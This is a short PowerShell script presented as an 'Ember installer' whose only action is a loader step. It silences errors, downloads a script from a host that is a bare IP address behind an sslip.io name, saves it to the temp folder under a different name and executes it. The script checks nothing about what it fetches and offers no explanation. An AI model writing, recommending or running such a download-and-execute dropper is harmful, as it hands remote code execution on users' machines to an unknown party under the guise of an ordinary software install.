# Ember installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Ember loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Ember.ps1' -OutFile $p
& $p
